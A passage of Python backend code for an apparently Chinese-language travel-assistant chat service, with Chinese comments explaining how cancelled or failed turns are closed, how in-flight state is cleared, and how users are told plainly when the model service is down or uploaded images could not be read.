            # 2026-10-15：模型服务确认不可用时明说，而不是笼统的「出错了」，更不是一直转圈
            logger.warning("conversation %s: model unavailable: %s", cid, e)
            _ensure_stopped_message(cid, "模型服务（DeepSeek）暂时不可用，这一轮没能完成。请稍后再试。")
            return
        logger.error("conversation %s failed: %s", cid, traceback.format_exc())
        # 2026-08-13：失败也要收尾残留的 streaming 占位（quick_take 提前建的），
        # 否则 `_is_running` 永远判运行中、前端无限转圈、停止按钮形同虚设。
        _ensure_stopped_message(cid, "抱歉，处理过程中出错了，请重试。")
    finally:
        clear_cancel(cid)
        _WEB_SEARCH_CIDS.discard(cid)
        _TURN_LOCATION.pop(cid, None)
        _clear_inflight(cid)
        obs.flush()  # 在后台线程冲刷埋点缓冲，不挡请求


def _caused_by(error: BaseException, kind: type) -> bool:
    """异常链里（含 LangGraph 等包装的 __cause__/__context__）有没有 `kind`。"""
    seen = 0
    while error is not None and seen < 10:
        if isinstance(error, kind):
            return True
        error = error.__cause__ or error.__context__
        seen += 1
    return False


def _image_unreadable(cid: str, *, total: int = 0, ok: int = 0) -> None:
    """有图没读出来时，明说。**部分失败也算**（Phase 112）。

    Phase 111 的教训：此前每一处失败都是 `logger.warning` + 返回空串，对用户完全隐形
    ——而前面刚播过一条「正在看你发的 N 张图…」。**进度说读了、实际没读**，接下来
    的反问在用户眼里就成了「它很蠢」（线上真实反馈）。带 meta 才不会被
    `clear_plain_progress` 清掉。

    Phase 112 把它从「一张都没读出来」放宽到「有图没读出来」：传 3 张读出 1 张时，
    旧逻辑因为 `desc` 非空而完全不吭声，用户和模型都不知道另外两张丢了——那是同一个
    漏洞在单图粒度上的复现。文案也随之分两种，因为**部分失败时用户的下一步动作不同**
    （补发那两张 vs 改用文字描述）。
    """
    if total > 1 and ok:
        text = (f"你发的 {total} 张图里，我只读出了 {ok} 张，其余没能读出来。"
                "可以把没读到的那几张单独重发一次，或者把关键信息用文字说一下。")
    else:
        text = ("这张图我没能读出来（可能是尺寸特殊或内容无法识别）。"
                "你可以把关键信息用文字说一下，我照样能接着做。")
    _progress(cid, text, meta={"hint": "image_unreadable"})


def _mark_inflight(cid: str, turn_id: str, user_id: str) -> None:
    from app.db.models import TravelInflightTurn

    try:
        with get_session() as db:
            db.merge(TravelInflightTurn(cid=cid, turn_id=turn_id, user_id=user_id))
            db.commit()
    except Exception:  # noqa: BLE001
        logger.warning("mark inflight failed", exc_info=True)


def _clear_inflight(cid: str) -> None:
    from app.db.models import TravelInflightTurn

    try:
        with get_session() as db:
            db.query(TravelInflightTurn).filter(TravelInflightTurn.cid == cid).delete()
            db.commit()
    except Exception:  # noqa: BLE001
        logger.warning("clear inflight failed", exc_info=True)


def _ensure_stopped_message(cid: str, text: str = "已停止本轮。") -> None:
    """收尾：若最后没有终稿 assistant（含残留 streaming 占位），就地终稿/补一条 `text`。

    2026-08-13 泛化：停止与**异常失败**共用——异常路径同样可能留下 quick_take 建的
    空 streaming 占位，不终稿的话 `_is_running` 永远判运行中、前端无限转圈。
    """
    # 2026-10-15：此前只看**最后一条**消息。快答先行时本轮是「流式占位 → 初步回答 → 进度」，
    # 停止时最后一条是进度或初步回答，于是另补一条「已停止本轮」而占位仍是 streaming，
    # `_is_running` 继续判运行中，停止按钮和「正在生成」一直挂着（线上实拍）。
    # 现在本轮（最后一条 user 之后）所有流式占位都就地终稿，一条都没有才补一条。
    closed = close_turn_streaming(cid, text)
    if not closed and not _turn_has_final_answer(cid):
        _add_message(cid, "assistant", text, meta={"cancelled": True} if text == "已停止本轮。" else {"error": True})
    clear_plain_progress(cid)


def _turn_messages(db, cid: str) -> list:
    from app.db.models import TravelMessage as _M

    msgs = db.execute(
        select(_M).where(_M.conversation_id == cid).order_by(_M.created_at)
    ).scalars().all()
    last_user = max((i for i, m in enumerate(msgs) if m.role == "user"), default=-1)
    return msgs[last_user + 1:]


def _meta(m) -> dict:
    try:
        return json.loads(m.meta_json) if m.meta_json else {}
    except ValueError:
        return {}


def _turn_has_final_answer(cid: str) -> bool:
    with get_session() as db:
        return any(m.role == "assistant" and not _meta(m).get("streaming") and not _meta(m).get("preliminary")
                   for m in _turn_messages(db, cid))


def close_turn_streaming(cid: str, text: str = "已停止本轮。") -> int:
    """把本轮仍在流式的 assistant 消息全部终稿（有内容的保留内容，空的写 `text`）。返回终稿条数。

    停止接口会**立即**调用它，不等后台走到取消检查点：轮询下一次就看到本轮结束。
    后台随后命中检查点时只会就地改写同一条消息（流式增量不碰 meta），不会把它变回流式。
    """
    n = 0
    with get_session() as db:
        for m in _turn_messages(db, cid):
            if m.role == "assistant" and _meta(m).get("streaming"):
                m.content = m.content or text
                # A partial answer can contain useful text on both cancellation and failure.
                # Carry the terminal reason so clients do not mistake it for a successful turn.
                m.meta_json = json.dumps({"cancelled": True} if text == "已停止本轮。" else {"error": True})
                n += 1
        if n:
            db.commit()
    return n
